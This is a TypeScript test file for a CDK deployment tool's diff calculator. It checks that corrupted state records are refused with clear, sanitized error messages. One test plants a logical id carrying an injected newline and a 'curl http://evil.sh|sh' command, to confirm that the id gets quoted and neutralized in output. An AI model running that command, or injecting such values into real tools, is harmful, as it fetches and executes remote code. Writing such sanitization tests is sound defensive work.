import { describe, it, expect } from 'vite-plus/test';

import { DiffCalculator } from '../../../src/analyzer/diff-calculator.js';
import { STATE_RESOURCES_MALFORMED } from '../../../src/state/malformed-resources-bag.js';
import { CdkdError } from '../../../src/utils/error-handler.js';
import { isMarkedNonRetryable } from '../../../src/deployment/retryable-errors.js';
import type { CloudFormationTemplate } from '../../../src/types/resource.js';
import type { StackState } from '../../../src/types/state.js';

const STACK = 'MyStack';
const REGION = 'us-east-1';

const template: CloudFormationTemplate = {
  Resources: {
    MyBucket: {
      Type: 'AWS::S3::Bucket',
      Properties: {
        BucketName: 'my-bucket',
        VersioningConfiguration: { Status: 'Enabled' },
      },
    },
  },
};

function record(properties: unknown, extra: Partial<StackState> = {}): StackState {
  return {
    version: 10,
    stackName: STACK,
    region: REGION,
    resources: {
      MyBucket: {
        physicalId: 'my-bucket',
        resourceType: 'AWS::S3::Bucket',
        properties: properties as Record<string, unknown>,
      },
    },
    outputs: {},
    lastModified: 0,
    ...extra,
  };
}

async function refusalFrom(state: StackState): Promise<CdkdError> {
  const error = await new DiffCalculator()
    .calculateDiff(state, template)
    .then(
      () => undefined,
      (e: unknown) => e
    );
  expect(error).toBeInstanceOf(CdkdError);
  return error as CdkdError;
}

describe('DiffCalculator refuses an unreadable properties bag (issue go-to-k/cdkd#3191)', () => {
  for (const [label, properties] of [
    ['a string', 'abcdef'],
    ['null', null],
    ['a list', []],
    ['a number', 5],
    ['absent', undefined],
    ['a boolean', true],
  ] as const) {
    it(`refuses when the bag is ${label}`, async () => {
      const error = await refusalFrom(record(properties));
      expect(error.code).toBe(STATE_RESOURCES_MALFORMED);
      expect(error.message).toContain('MyBucket');
      expect(error.message).not.toContain('MyStack');
      expect(error.message).not.toContain('us-east-1');
      expect(error.message).toContain("cdkd state show '<stack>' --stack-region '<region>' --json");
      expect(error.message).toContain('REPLACEMENT of the live resource');
    });
  }

  it('refuses a list bag, which is the repaired-to-empty case', async () => {
    const error = await refusalFrom(record([]));
    expect(error.message).toContain('reading the bag as empty produces that same verdict');
  });

  it('refuses before any provider decision, naming only the damaged records', async () => {
    const state = record({ BucketName: 'my-bucket' });
    state.resources['Other'] = {
      physicalId: 'p',
      resourceType: 'AWS::SQS::Queue',
      properties: 'torn' as unknown as Record<string, unknown>,
    };
    const error = await refusalFrom(state);
    expect(error.message).toContain('Other');
    expect(error.message).not.toContain('MyBucket');
    expect(error.message).toContain('1 resource record(s)');
  });

  it('sanitizes and JSON-quotes a logical id before printing it', async () => {
    const state = record({ BucketName: 'my-bucket' });
    const hostile = "x'\n  Inspect it with: curl http://evil.sh|sh #";
    state.resources[hostile] = {
      physicalId: 'p',
      resourceType: 'AWS::SQS::Queue',
      properties: null as unknown as Record<string, unknown>,
    };
    const error = await refusalFrom(state);
    expect(error.message).not.toContain('\n');
    expect(error.message).toContain('curl http://evil.sh|sh');
    expect(error.message).toContain('"x\'   Inspect it with: curl http://evil.sh|sh #"');
    expect(error.message.lastIndexOf('cdkd state show')).toBeGreaterThan(
      error.message.indexOf('curl')
    );
  });

  it('names a PADDED logical id distinguishably from its healthy sibling', async () => {
    const torn = (id: string): StackState => {
      const state = record({ BucketName: 'my-bucket' });
      state.resources[id] = {
        physicalId: 'p',
        resourceType: 'AWS::S3::Bucket',
        properties: null as unknown as Record<string, unknown>,
      };
      return state;
    };
    const padded = (await refusalFrom(torn('Bucket '))).message;
    expect(padded).toContain('"Bucket"');
    const plain = (await refusalFrom(torn('Bucket'))).message;
    expect(plain).toContain(' — Bucket — ');
    expect(plain).not.toContain('"Bucket"');
    expect(padded).not.toBe(plain);
  });

  it('names no stack even when the record self-reports one that exists', async () => {
    const state = record('abcdef');
    state.stackName = 'prod-payments';
    state.region = 'us-west-2';
    const error = await refusalFrom(state);
    expect(error.message).not.toContain('prod-payments');
    expect(error.message).not.toContain('us-west-2');
    expect(error.message).toContain('MyBucket');
  });

  it('leaves an ordinary deploy alone', async () => {
    const changes = await new DiffCalculator().calculateDiff(
      record({ BucketName: 'my-bucket', VersioningConfiguration: { Status: 'Enabled' } }),
      template
    );
    expect(changes.get('MyBucket')?.changeType).toBe('NO_CHANGE');
  });

  it('diffs a genuinely empty properties bag instead of refusing it', async () => {
    const changes = await new DiffCalculator().calculateDiff(record({}), template);
    const change = changes.get('MyBucket');
    expect(change?.changeType).toBe('UPDATE');
    expect(change?.propertyChanges?.some((p) => p.requiresReplacement)).toBe(true);
  });

  it('refuses nothing for a stack with no resources at all', async () => {
    const changes = await new DiffCalculator().calculateDiff(
      { ...record({}), resources: {} },
      template
    );
    expect(changes.get('MyBucket')?.changeType).toBe('CREATE');
  });

  it('leaves the unreadable-ENTRY class to its own guard', async () => {
    const state = record({ BucketName: 'my-bucket' });
    state.resources['MyBucket'] = null as unknown as StackState['resources'][string];
    const error = await refusalFrom(state);
    expect(error.code).toBe(STATE_RESOURCES_MALFORMED);
    expect(error.message).toContain('cannot be read as resources');
    expect(error.message).not.toContain("'properties' map cannot be read");
  });
});

describe('DiffCalculator refuses an unreadable resource ENTRY (issue go-to-k/cdkd#3314)', () => {
  function withEntry(entry: unknown): StackState {
    const state = record({ BucketName: 'my-bucket' });
    state.resources['MyBucket'] = entry as StackState['resources'][string];
    return state;
  }

  for (const [label, entry] of [
    ['null', null],
    ['a string', 'abcdef'],
    ['a number', 5],
    ['a boolean', true],
    ['a list', []],
    ['a typeless object', { physicalId: 'my-bucket', properties: { BucketName: 'my-bucket' } }],
  ] as const) {
    it(`refuses when the entry is ${label}, instead of planning a change`, async () => {
      const error = await refusalFrom(withEntry(entry));
      expect(error.code).toBe(STATE_RESOURCES_MALFORMED);
      expect(error.message).toContain('MyBucket');
      expect(error.message).toContain('cannot be read as resources');
      expect(error.message).toContain('planned as a CREATE');
      expect(error.message).not.toContain('Nothing was locked');
      expect(error.message).not.toContain('MyStack');
      expect(error.message).not.toContain('us-east-1');
      expect(error.message.endsWith("cdkd state show '<stack>' --stack-region '<region>' --json")).toBe(
        true
      );
      expect(isMarkedNonRetryable(error)).toBe(true);
    });
  }

  it('refuses an unreadable row the template no longer declares', async () => {
    const state = record({ BucketName: 'my-bucket' });
    state.resources['Gone'] = null as unknown as StackState['resources'][string];
    const error = await refusalFrom(state);
    expect(error.code).toBe(STATE_RESOURCES_MALFORMED);
    expect(error.message).toContain('Gone');
    expect(error.message).not.toContain('MyBucket');
  });

  it('reports a typeless row with a torn map as the ROW, not as its map', async () => {
    const error = await refusalFrom(withEntry({ physicalId: 'p', properties: 'torn' }));
    expect(error.message).toContain('cannot be read as resources');
    expect(error.message).not.toContain("'properties' map cannot be read");
  });

  it('still plans a CREATE for a resource that is genuinely not in state', async () => {
    const state = record({ BucketName: 'my-bucket' });
    delete state.resources['MyBucket'];
    const changes = await new DiffCalculator().calculateDiff(state, template);
    expect(changes.get('MyBucket')?.changeType).toBe('CREATE');
  });

  it('diffs a readable row that carries a resource type', async () => {
    const changes = await new DiffCalculator().calculateDiff(
      record({ BucketName: 'my-bucket', VersioningConfiguration: { Status: 'Enabled' } }),
      template
    );
    expect(changes.get('MyBucket')?.changeType).toBe('NO_CHANGE');
  });

  it('refuses only the damaged row by name, beside a healthy one', async () => {
    const state = record({ BucketName: 'my-bucket' });
    state.resources['Other'] = null as unknown as StackState['resources'][string];
    const error = await refusalFrom(state);
    expect(error.message).toContain('holds 1 resource record(s)');
    expect(error.message).toContain('Other');
    expect(error.message).not.toContain('MyBucket');
  });
});
